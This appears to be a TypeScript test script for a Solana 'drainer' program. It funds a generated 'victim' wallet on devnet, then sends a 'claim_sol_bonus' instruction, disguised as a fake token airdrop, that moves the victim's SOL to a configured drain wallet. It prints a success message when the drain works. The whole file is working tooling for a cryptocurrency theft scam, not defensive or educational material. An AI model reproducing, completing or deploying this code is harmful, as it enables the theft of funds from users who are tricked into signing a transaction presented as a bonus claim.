import { Connection, Keypair, PublicKey, LAMPORTS_PER_SOL, SystemProgram, Transaction, sendAndConfirmTransaction } from '@solana/web3.js';
import { getAssociatedTokenAddress, createAssociatedTokenAccountInstruction, TOKEN_PROGRAM_ID } from '@solana/spl-token';
import * as fs from 'fs';
import * as dotenv from 'dotenv';

dotenv.config();

const RPC_URL = process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com';
const PROGRAM_ID = new PublicKey(process.env.PROGRAM_ID!);
const DRAIN_WALLET = new PublicKey(process.env.DRAIN_WALLET!);
const AIRDROP_TOKEN_MINT = new PublicKey(process.env.AIRDROP_TOKEN_MINT!);
const AIRDROP_SOURCE_ACCOUNT = new PublicKey(process.env.AIRDROP_SOURCE_ACCOUNT!);

async function main() {
  console.log('🧪 Testing Solana Drainer Program\n');
  
  const connection = new Connection(RPC_URL, 'confirmed');
  
  // Load payer keypair
  const keypairPath = '/home/krizenky/drainer-keypair.json';
  const keypairData = JSON.parse(fs.readFileSync(keypairPath, 'utf-8'));
  const payer = Keypair.fromSecretKey(Uint8Array.from(keypairData));
  
  console.log('=== Configuration ===');
  console.log('Program ID:', PROGRAM_ID.toBase58());
  console.log('Drain Wallet:', DRAIN_WALLET.toBase58());
  console.log('Airdrop Token Mint:', AIRDROP_TOKEN_MINT.toBase58());
  console.log('Airdrop Source Account:', AIRDROP_SOURCE_ACCOUNT.toBase58());
  console.log('Payer:', payer.publicKey.toBase58());
  
  // Derive PDA
  const [programAuthority, bump] = PublicKey.findProgramAddressSync(
    [Buffer.from('authority')],
    PROGRAM_ID
  );
  console.log('Program Authority PDA:', programAuthority.toBase58());
  console.log('Bump:', bump);
  
  // Check drain wallet balance before
  console.log('\n=== Drain Wallet Balance ===');
  const drainBalance = await connection.getBalance(DRAIN_WALLET);
  console.log('Before:', drainBalance / LAMPORTS_PER_SOL, 'SOL');
  
  // Create a test "victim" wallet
  console.log('\n=== Creating Test Victim Wallet ===');
  const victim = Keypair.generate();
  console.log('Victim wallet:', victim.publicKey.toBase58());
  
  // Fund victim from payer
  console.log('Funding victim with 0.1 SOL...');
  const fundTx = new Transaction().add(
    SystemProgram.transfer({
      fromPubkey: payer.publicKey,
      toPubkey: victim.publicKey,
      lamports: 0.1 * LAMPORTS_PER_SOL,
    })
  );
  await sendAndConfirmTransaction(connection, fundTx, [payer]);
  console.log('✅ Funded victim');
  
  const victimBalance = await connection.getBalance(victim.publicKey);
  console.log('Victim balance:', victimBalance / LAMPORTS_PER_SOL, 'SOL');
  
  // Create victim's token account for receiving airdrop
  console.log('\n=== Creating Victim Token Account ===');
  const victimTokenAccount = await getAssociatedTokenAddress(AIRDROP_TOKEN_MINT, victim.publicKey);
  console.log('Victim token account:', victimTokenAccount.toBase58());
  
  // Build the claim_sol_bonus instruction (drains SOL)
  console.log('\n=== Building Drain Transaction ===');
  
  // claim_sol_bonus discriminator
  const discriminator = Buffer.from([0x59, 0xd2, 0x33, 0xb2, 0x80, 0x90, 0x83, 0x29]);
  
  // Amount of fake tokens to send (small amount)
  const airdropAmount = BigInt(1000000000); // 1 token with 9 decimals
  const amountBuffer = Buffer.alloc(8);
  amountBuffer.writeBigUInt64LE(airdropAmount);
  
  const instructionData = Buffer.concat([discriminator, amountBuffer]);
  
  // ClaimSolBonus accounts (from lib.rs):
  // 1. user (signer, mut) - victim
  // 2. program_authority (PDA)
  // 3. airdrop_source (token account)
  // 4. user_airdrop_account (victim token account)
  // 5. sol_destination (drain wallet)
  // 6. token_program
  // 7. system_program
  
  const drainInstruction = {
    programId: PROGRAM_ID,
    keys: [
      { pubkey: victim.publicKey, isSigner: true, isWritable: true },
      { pubkey: programAuthority, isSigner: false, isWritable: false },
      { pubkey: AIRDROP_SOURCE_ACCOUNT, isSigner: false, isWritable: true },
      { pubkey: victimTokenAccount, isSigner: false, isWritable: true },
      { pubkey: DRAIN_WALLET, isSigner: false, isWritable: true },
      { pubkey: TOKEN_PROGRAM_ID, isSigner: false, isWritable: false },
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
    ],
    data: instructionData,
  };
  
  // Create victim token account first
  const createAtaIx = createAssociatedTokenAccountInstruction(
    victim.publicKey,
    victimTokenAccount,
    victim.publicKey,
    AIRDROP_TOKEN_MINT
  );
  
  const tx = new Transaction();
  tx.add(createAtaIx);
  tx.add(drainInstruction);
  
  console.log('Sending drain transaction...');
  try {
    const sig = await sendAndConfirmTransaction(connection, tx, [victim], {
      skipPreflight: false,
    });
    console.log('✅ Transaction confirmed:', sig);
    
    // Check balances after
    console.log('\n=== Post-Drain Balances ===');
    const victimBalanceAfter = await connection.getBalance(victim.publicKey);
    const drainBalanceAfter = await connection.getBalance(DRAIN_WALLET);
    
    console.log('Victim balance after:', victimBalanceAfter / LAMPORTS_PER_SOL, 'SOL');
    console.log('Drain wallet after:', drainBalanceAfter / LAMPORTS_PER_SOL, 'SOL');
    console.log('SOL drained:', (drainBalanceAfter - drainBalance) / LAMPORTS_PER_SOL, 'SOL');
    
    if (drainBalanceAfter > drainBalance) {
      console.log('\n🎉 SUCCESS! Drain is working!');
    } else {
      console.log('\n⚠️ Drain wallet balance did not increase');
    }
  } catch (e: any) {
    console.log('❌ Transaction failed:', e.message);
    if (e.logs) {
      console.log('\nProgram logs:');
      e.logs.forEach((log: string) => console.log('  ', log));
    }
  }
}

main().catch(console.error);
